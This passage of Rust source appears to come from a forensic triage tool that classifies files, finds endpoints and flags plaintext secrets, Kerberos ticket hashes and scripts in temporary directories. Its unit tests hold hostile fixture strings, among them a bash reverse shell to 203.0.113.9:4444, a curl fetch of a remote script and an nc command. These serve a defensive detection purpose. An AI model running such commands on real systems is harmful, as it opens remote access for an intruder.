            "secret-plaintext-in-configuration", if readable { Level::Low } else { Level::Info }, "T1552.001", "Credential Access",
            "Plaintext secret in a configuration file",
            format!("{path} (mode {}) holds {} plaintext secrets under the keys {}", record["mode"].as_str().unwrap_or("?"), plain.len(), plain.iter().take(8).copied().collect::<Vec<_>>().join(", ")),
            "If an intruder could read this file, treat these secrets as exposed; check access to the file in audit records",
        );
    }
    out
}

/// `artifact-hashes.csv`: one row per file whose content was read.
pub fn hashes_csv(records: &[Value]) -> Vec<u8> {
    let mut out = b"host,path,size,sha256,kind,modified\n".to_vec();
    for record in records.iter().filter(|r| r["sha256"].is_string()) {
        for (i, field) in ["host", "path", "size", "sha256", "kind", "modified"].iter().enumerate() {
            if i > 0 {
                out.push(b',');
            }
            match &record[field] {
                Value::String(text) => nixcavate_core::row::csv_field(&mut out, text.as_bytes()),
                Value::Null => {}
                other => out.extend_from_slice(other.to_string().as_bytes()),
            }
        }
        out.push(b'\n');
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use nixcavate_source::{discover, Source};

    #[test]
    fn places_are_recognised_under_any_prefix() {
        for (path, expected) in [
            ("[root]/tmp/ReadStore.class", Some(Place::Temp)),
            ("tmp/x", Some(Place::Temp)),
            ("collection/[root]/var/tmp/.hidden/a", Some(Place::Temp)),
            ("dev/shm/payload", Some(Place::Temp)),
            ("run/user/1000/x.sh", Some(Place::Temp)),
            ("home/alice/tools/scan.py", Some(Place::Home)),
            ("root/out.txt", Some(Place::Home)),
            ("home/alice/photo.jpg", None),
            ("home/alice/.cache/pip/x.py", None),
            ("home/alice/node_modules/a/b.js", None),
            ("var/lib/app/store.jceks", Some(Place::Config)),
            ("var/lib/dpkg/status.txt", None),
            ("opt/app/standalone/configuration/standalone.xml", Some(Place::Config)),
            ("opt/app/conf/app.properties", Some(Place::Config)),
            ("mnt/sysvol/Policies/{1}/Machine/Preferences/Groups/Groups.xml", Some(Place::Config)),
            ("etc/passwd", None),
            ("usr/bin/ls", None),
            ("var/log/syslog", None),
        ] {
            assert_eq!(place(path), expected, "{path}");
        }
    }

    #[test]
    fn kinds_entropy_and_endpoints() {
        assert_eq!(kind(b"\x7fELF\x02\x01\x01", "x"), "elf");
        assert_eq!(kind(&[0xCA, 0xFE, 0xBA, 0xBE, 0, 0, 0, 52, 0, 10], "A.class"), "java-class");
        assert_eq!(kind(&[0xCA, 0xFE, 0xBA, 0xBE, 0, 0, 0, 2, 0, 10], "universal"), "mach-o");
        assert_eq!(kind(b"PK\x03\x04....META-INF/MANIFEST.MF", "x"), "java-archive");
        assert_eq!(kind(b"PK\x03\x04....", "x.zip"), "zip");
        assert_eq!(kind(b"#!/bin/sh\nid\n", "x"), "script");
        assert_eq!(kind(b"import os\n", "a.py"), "script");
        assert_eq!(kind(b"public class A {}\n", "A.java"), "java-source");
        assert_eq!(kind(b"hello\n", "notes"), "text");
        assert_eq!(kind(&[0, 1, 2, 3, 255], "x"), "data");
        assert_eq!(entropy(&[7; 1000]), 0.0);
        assert_eq!(entropy(&(0..=255u8).cycle().take(4096).collect::<Vec<_>>()), 8.0);
        let text = b"curl http://198.51.100.7:8080/a.sh; version 1.2.3.4 and 2.0.0.1; nc 203.0.113.9 4444; xmlns http://www.w3.org/2000; ftp://u:secretpw@files.test/x";
        assert_eq!(
            endpoints(text),
            ["203.0.113.9", "ftp://u:[redacted]@files.test/x", "http://198.51.100.7:8080/a.sh"]
        );
        let class = b"\xCA\xFE\xBA\xBE....java/lang/Runtime..org/wildfly/security/credential/store/CredentialStore..javax/crypto/Cipher";
        assert_eq!(capabilities(class, "java-class"), ["credential-store-access", "cryptography", "runs-commands"]);
        assert_eq!(capabilities(b"\x7fELF /bin/sh krb5 LD_PRELOAD", "elf"), ["library-preload"]);
    }

    fn triage(files: &[(&str, &[u8])], budget: &Budget, iocs: &Iocs) -> Summary {
        let source = Source::from_memory(files);
        let hosts = discover(&source, None);
        run(&hosts, &|_| true, budget, iocs)
    }

    #[test]
    fn files_are_described_and_findings_follow() {
        let class: Vec<u8> = [
            &[0xCA, 0xFE, 0xBA, 0xBE, 0, 0, 0, 52][..],
            b"ReadStore org/wildfly/security/credential/store/CredentialStore",
        ]
        .concat();
        let roast = b"[-] KDC_ERR_S_PRINCIPAL_UNKNOWN\n$krb5tgs$18$svc$CORP.EXAMPLE$*http/web*$aa$bbccddeeff00112233\n";
        let files: [(&str, &[u8]); 8] = [
            ("etc/passwd", b"root:x:0:0:root:/root:/bin/bash\n"),
            ("etc/hostname", b"web01\n"),
            ("tmp/ReadStore.class", &class),
            ("tmp/.x/run.sh", b"#!/bin/bash\nbash -i >& /dev/tcp/203.0.113.9/4444 0>&1\n"),
            ("tmp/notes.txt", b"just text\n"),
            ("tmp/systemd-private-abc/tmp/x.sh", b"#!/bin/sh\n"),
            ("root/roast.txt", roast),
            ("usr/bin/tool", b"\x7fELF"),
        ];
        let iocs = Iocs::from_text("203.0.113.9\n").unwrap();
        let summary = triage(&files, &Budget::new(1 << 20, 1 << 20), &iocs);
        let paths: Vec<&str> = summary.records.iter().map(|r| r["path"].as_str().unwrap()).collect();
        assert_eq!(paths, ["/root/roast.txt", "/tmp/.x/run.sh", "/tmp/ReadStore.class", "/tmp/notes.txt"]);
        assert_eq!(summary.examined, 4);

        let class_record = &summary.records[2];
        assert_eq!((class_record["kind"].as_str(), class_record["host"].as_str()), (Some("java-class"), Some("web01")));
        assert_eq!(class_record["sha256"].as_str().map(str::len), Some(64));
        let ids = |record: &Value| {
            findings(record, &HashMap::new()).iter().map(|f| (f.id.clone(), f.severity)).collect::<Vec<_>>()
        };
        assert_eq!(ids(class_record), [("file-java-code-in-temporary-directory".to_string(), Level::High)]);
        let script = &summary.records[1];
        assert_eq!(script["shebang"], "/bin/bash");
        assert_eq!(script["hidden"], true);
        assert_eq!(
            ids(script),
            [
                ("file-script-in-temporary-directory".to_string(), Level::Medium),
                ("ioc-match-in-file".to_string(), Level::High)
            ]
        );
        assert!(ids(&summary.records[3]).is_empty(), "plain text in /tmp is listed, not a finding");
        let roast_findings = findings(&summary.records[0], &HashMap::new());
        assert_eq!(roast_findings[0].id, "secret-kerberos-ticket-hashes");
        assert!(
            roast_findings[0].reasoning.contains("1 service-ticket hashes (aes256-cts-hmac-sha1-96: 1)"),
            "{}",
            roast_findings[0].reasoning
        );
        let everything = format!("{:?}{}", roast_findings, serde_json::to_string(&summary.records).unwrap());
        assert!(!everything.contains("bbccddeeff00112233"), "the ticket is never copied");

        let csv = String::from_utf8(hashes_csv(&summary.records)).unwrap();
        assert_eq!(csv.lines().count(), 5);
        assert!(csv.lines().nth(3).unwrap().starts_with("web01,/tmp/ReadStore.class,"));
    }

    #[test]
    fn libraries_in_a_temporary_tree_are_rated_by_what_is_around_them() {
        let file = |path: &str| {
            json!({"host":"web01","artifact":ARTIFACT,"path":path,"place":"temporary-directory","kind":"elf","sha256":"00",
                   "hidden":false,"setuid":false,"setgid":false,"capabilities":[],"endpoints":[],"indicators":[]})
        };
        let mut records: Vec<Value> =
            (0..6).map(|n| file(&format!("/tmp/pkg-root/usr/lib64/libpart{n}.so.1.{n}"))).collect();
        records[0]["endpoints"] = json!(["http://www.project.example/"]);
        records.push(file("/tmp/.cache/libhook.so"));
        records.push(file("/tmp/pkg-root/usr/bin/tool"));
        let mut odd = file("/tmp/pkg-root/usr/lib64/libodd.so");
        odd["endpoints"] = json!(["203.0.113.9:4444"]);
        records.push(odd);
        let trees = library_trees(&records);
        assert_eq!(trees.get(&("web01".to_string(), "/tmp/pkg-root".to_string())), Some(&6));
        let level = |record: &Value| findings(record, &trees)[0].severity;
        assert!(records[..6].iter().all(|r| level(r) == Level::Low));
        assert!(findings(&records[0], &trees)[0].reasoning.contains("one of 6 under /tmp/pkg-root"));
        // A library on its own, a program, and a library that names an endpoint stay leads.
        assert_eq!(
            (level(&records[6]), level(&records[7]), level(&records[8])),
            (Level::Medium, Level::High, Level::High)
        );
    }

    #[test]
    fn a_file_over_budget_is_listed_unread() {
        let big = vec![b'a'; 5000];
        let files: [(&str, &[u8]); 4] = [
            ("etc/passwd", b"root:x:0:0::/root:/bin/sh\n"),
            ("tmp/a.bin", &big),
            ("tmp/b.sh", b"#!/bin/sh\n"),
            ("tmp/c.sh", b"#!/bin/sh\nid\n"),
        ];
        let summary = triage(&files, &Budget::new(1000, 12), &Iocs::empty());
        let read: Vec<(&str, bool)> = summary
            .records
            .iter()
            .map(|r| (r["path"].as_str().unwrap(), r["content_read"].as_bool().unwrap()))
            .collect();
        assert_eq!(read, [("/tmp/a.bin", false), ("/tmp/b.sh", true), ("/tmp/c.sh", false)]);
        assert_eq!((summary.examined, summary.not_read, summary.not_read_bytes), (1, 2, 5013));
        assert!(summary.records[0]["sha256"].is_null());
        assert!(findings(&summary.records[0], &HashMap::new()).is_empty());
    }
}
